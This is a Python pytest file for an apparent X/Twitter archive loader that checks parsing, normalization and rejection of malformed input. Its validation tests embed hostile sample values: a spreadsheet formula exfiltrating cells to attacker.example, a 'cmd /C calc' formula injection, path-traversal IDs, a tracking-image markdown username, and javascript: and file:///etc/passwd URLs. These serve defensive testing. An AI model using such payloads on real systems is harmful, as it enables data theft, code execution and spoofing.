import json
from pathlib import Path
from typing import Any

import pytest

from erase_proto.enums.post import LangClass, PostKind
from erase_proto.errors import AppError, ErrorCode
from erase_proto.repositories.archive_repository import ArchiveRepository
from erase_proto.schemas.archive import Archive
from erase_proto.schemas.settings import UploadSettings
from erase_proto.schemas.text import Lexicon
from erase_proto.services.archive_service import ArchiveService

UPLOAD = UploadSettings()


def test_parse_ytd_takes_everything_after_first_equals() -> None:
    assert ArchiveRepository.parse_ytd('window.YTD.x.part0 = [{"a": "b=c"}]') == [{"a": "b=c"}]
    with pytest.raises(AppError) as e:
        ArchiveRepository.parse_ytd("[1, 2]")
    assert e.value.code == ErrorCode.ARCHIVE_INVALID
    with pytest.raises(AppError) as e:
        ArchiveRepository.parse_ytd("window.YTD.x.part0 = [1,")
    assert e.value.code == ErrorCode.ARCHIVE_INVALID


def test_loads_all_parts_in_file_order(archive: Archive) -> None:
    ids = [w["tweet"]["id_str"] for w in archive.wrappers]
    assert ids == [
        "1700000000000000001",
        "1700000000000000002",
        "1700000000000000003",
        "1700000000000000004",
        "1700000000000000005",
        "1700000000000000006",
        "1600000000000000007",
        "1700000000000000008",
        "999999999999999999",
    ]


def test_posts_sorted_by_time_then_numeric_id(archive: Archive) -> None:
    ids = [p.id for p in archive.posts]
    assert ids[0] == "1600000000000000007"  # 2023, from part1
    # Same second: the 18-digit ID is numerically smaller, so it comes first.
    i = ids.index("999999999999999999")
    assert ids[i + 1] == "1700000000000000002"


def test_zip_and_folder_give_the_same_posts(archive: Archive, archive_zip: Path, lexicon: Lexicon) -> None:
    z = ArchiveService.load(archive_zip, lexicon, UPLOAD)
    assert z.posts == archive.posts
    assert z.wrappers == archive.wrappers


def test_normalized_post_fields(archive: Archive) -> None:
    p = archive.by_id["1700000000000000001"]
    assert p.model_dump(mode="json") == {
        "id": "1700000000000000001",
        "created_at": "2024-01-15T10:00:00Z",
        "kind": "post",
        "text": "Shipping a new CLI today &amp; it works #rust https://t.co/abc123",
        "clean_text": "Shipping a new CLI today & it works #rust",
        "x_lang": "en",
        "lang_class": "latin",
        "reply_to_id": None,
        "reply_to_handle": None,
        "repost_of_handle": None,
        "likes": 12,
        "reposts": 3,
        "urls": ["https://example.com/cli"],
        "mentions": [],
        "hashtags": ["rust"],
        "has_media": False,
    }
    assert list(p.model_dump()) == list(p.model_dump(mode="json"))


def test_kinds_and_quirks(archive: Archive) -> None:
    reply = archive.by_id["1700000000000000003"]
    assert reply.kind == PostKind.REPLY
    assert reply.reply_to_id == "1600000000000000000"
    assert reply.reply_to_handle == "friend_1"
    assert reply.clean_text == "ana msh 3aref leh keda"
    assert reply.lang_class == LangClass.ARABIZI
    assert reply.mentions == ["friend_1", "other_2"]

    repost = archive.by_id["1700000000000000004"]
    assert repost.kind == PostKind.REPOST
    assert repost.repost_of_handle == "techwriter"
    assert repost.reposts == 5 and repost.likes == 0
    assert repost.clean_text.startswith("Large language models")

    media = archive.by_id["1700000000000000005"]
    assert media.has_media is True
    assert media.clean_text == "" and media.lang_class == LangClass.NONE
    assert media.x_lang == "zxx"

    assert archive.by_id["1700000000000000006"].lang_class == LangClass.NONE  # emoji only
    assert archive.by_id["1700000000000000002"].lang_class == LangClass.ARABIC
    assert archive.by_id["1600000000000000007"].lang_class == LangClass.ARABIC

    self_reply = archive.by_id["1700000000000000008"]
    assert self_reply.kind == PostKind.REPLY
    assert self_reply.clean_text == "Part two: the parser reads multi-part archives <3"


def test_likes_with_missing_full_text(archive: Archive) -> None:
    assert len(archive.likes) == 3
    assert archive.likes[2].full_text is None
    assert archive.likes[1].full_text == "صباح الخير على الجميع"


def test_account_never_keeps_email(archive: Archive) -> None:
    acc = archive.account
    assert acc is not None
    assert acc.account_id == "4242" and acc.username == "erase_test"
    assert "email" not in acc.model_dump()
    assert "not-real@example.invalid" not in repr(archive.account)


def test_deleted_tweets_loaded_separately(archive: Archive) -> None:
    assert [d.id for d in archive.deleted] == ["1650000000000000001"]
    assert archive.deleted[0].deleted_at == "Sun Sep 10 09:00:00 +0000 2023"
    assert "1650000000000000001" not in archive.by_id


def test_counts(archive: Archive) -> None:
    c = ArchiveService.counts(archive)
    assert c.posts == 9
    assert c.kinds == {PostKind.POST: 6, PostKind.REPLY: 2, PostKind.REPOST: 1}
    assert c.lang_class[LangClass.NONE] == 2
    assert c.likes == 3 and c.likes_with_text == 2 and c.deleted == 1
    assert c.first == "2023-06-01T12:00:00Z" and c.last == archive.posts[-1].created_at


def test_missing_tweets_file(tmp_path: Path, lexicon: Lexicon) -> None:
    (tmp_path / "data").mkdir()
    with pytest.raises(AppError) as e:
        ArchiveService.load(tmp_path, lexicon, UPLOAD)
    assert e.value.code == ErrorCode.ARCHIVE_HAS_NO_TWEETS


def test_missing_path(tmp_path: Path, lexicon: Lexicon) -> None:
    with pytest.raises(AppError) as e:
        ArchiveService.load(tmp_path / "nope", lexicon, UPLOAD)
    assert e.value.code == ErrorCode.ARCHIVE_NOT_FOUND


def _tweet(id_str: str, text: str, **extra: Any) -> dict[str, Any]:
    return {"tweet": {"id_str": id_str, "created_at": "Wed Jan 01 00:00:00 +0000 2020", "full_text": text, **extra}}


def _write_archive(root: Path, tweets: Any, account: Any = None, likes: Any = None) -> Path:
    data = root / "data"
    data.mkdir(parents=True)
    (data / "tweets.js").write_text("window.YTD.tweets.part0 = " + json.dumps(tweets), encoding="utf-8")
    if account is not None:
        (data / "account.js").write_text("window.YTD.account.part0 = " + json.dumps(account), encoding="utf-8")
    if likes is not None:
        (data / "like.js").write_text("window.YTD.like.part0 = " + json.dumps(likes), encoding="utf-8")
    return root


def _account(account_id: str = "4242", username: str = "erase_test") -> list[dict[str, Any]]:
    return [{"account": {"accountId": account_id, "username": username}}]


VALID_TWEETS = [
    _tweet("11", "الحمد لله على كل حال"),
    _tweet("12", "ana msh 3aref leh keda"),
    _tweet("13", "عندي meeting بكرة", in_reply_to_status_id_str="11"),
]


def test_valid_hand_written_archive_loads(tmp_path: Path, lexicon: Lexicon) -> None:
    archive = ArchiveService.load(_write_archive(tmp_path / "a", VALID_TWEETS, _account()), lexicon, UPLOAD)
    assert [p.id for p in archive.posts] == ["11", "12", "13"]
    assert archive.by_id["13"].reply_to_id == "11"


@pytest.mark.parametrize(
    "tweets",
    [
        [_tweet("1_0", '=HYPERLINK("https://attacker.example/?d="&A1,"click")')],
        [_tweet(" 11\n", "@SUM(1+1)*cmd|' /C calc'!A0")],
        [_tweet("../../tweets/999", "مرحبا")],
        [_tweet("123456789012345678901", "ana mesh fahem")],
        [_tweet("11", "رد", in_reply_to_status_id_str="../11")],
        [_tweet("11", "mixed عربي text", created_at="yesterday")],
        [_tweet("11", "hello", favorite_count="many")],
        [_tweet("11", "hello", entities=["not", "an", "object"])],
        [{"not_a_tweet": {}}],
        [["a list, not a wrapper"]],
        {"tweet": "an object, not a list"},
    ],
)
def test_malformed_tweets_make_the_archive_invalid(tmp_path: Path, lexicon: Lexicon, tweets: Any) -> None:
    root = _write_archive(tmp_path / "a", tweets, _account())
    with pytest.raises(AppError) as e:
        ArchiveService.load(root, lexicon, UPLOAD)
    assert e.value.code == ErrorCode.ARCHIVE_INVALID


@pytest.mark.parametrize(
    "account",
    [
        _account(account_id="../../../../escaped/pwn"),
        _account(account_id=""),
        _account(username="![x](https://attacker.example/px.gif)"),
        _account(username="erase\u202etset"),
        _account(username="a_handle_that_is_too_long"),
        _account(username="عربي"),
        [{"account": "not an object"}],
    ],
)
def test_malformed_account_makes_the_archive_invalid(tmp_path: Path, lexicon: Lexicon, account: Any) -> None:
    root = _write_archive(tmp_path / "a", VALID_TWEETS, account)
    with pytest.raises(AppError) as e:
        ArchiveService.load(root, lexicon, UPLOAD)
    assert e.value.code == ErrorCode.ARCHIVE_INVALID


def test_malformed_deleted_tweet_makes_the_archive_invalid(tmp_path: Path, lexicon: Lexicon) -> None:
    root = _write_archive(tmp_path / "a", VALID_TWEETS, _account())
    deleted = [_tweet("x1", "حذفته", deleted_at="Sun Sep 10 09:00:00 +0000 2023")]
    (root / "data" / "deleted-tweets.js").write_text("window.YTD.deleted_tweets.part0 = " + json.dumps(deleted))
    with pytest.raises(AppError) as e:
        ArchiveService.load(root, lexicon, UPLOAD)
    assert e.value.code == ErrorCode.ARCHIVE_INVALID


def test_only_web_links_are_kept(tmp_path: Path, lexicon: Lexicon) -> None:
    urls = [
        {"url": "https://t.co/a", "expanded_url": "javascript:alert(document.cookie)"},
        {"url": "https://t.co/b", "expanded_url": "HTTPS://example.com/عربي"},
        {"url": "https://t.co/c", "expanded_url": "file:///etc/passwd"},
        {"url": "https://t.co/d", "expanded_url": "http://example.com/keda"},
    ]
    tweets = [_tweet("11", "links: روابط w keda https://t.co/a", entities={"urls": urls})]
    likes = [
        {"like": {"tweetId": "21", "fullText": "صباح الخير", "expandedUrl": "javascript:alert(1)"}},
        {"like": {"tweetId": "22", "fullText": "sabah el 5eir", "expandedUrl": "https://x.com/i/web/status/22"}},
    ]
    archive = ArchiveService.load(_write_archive(tmp_path / "a", tweets, _account(), likes), lexicon, UPLOAD)
    assert archive.by_id["11"].urls == ["HTTPS://example.com/عربي", "http://example.com/keda"]
    assert [like.expanded_url for like in archive.likes] == [None, "https://x.com/i/web/status/22"]
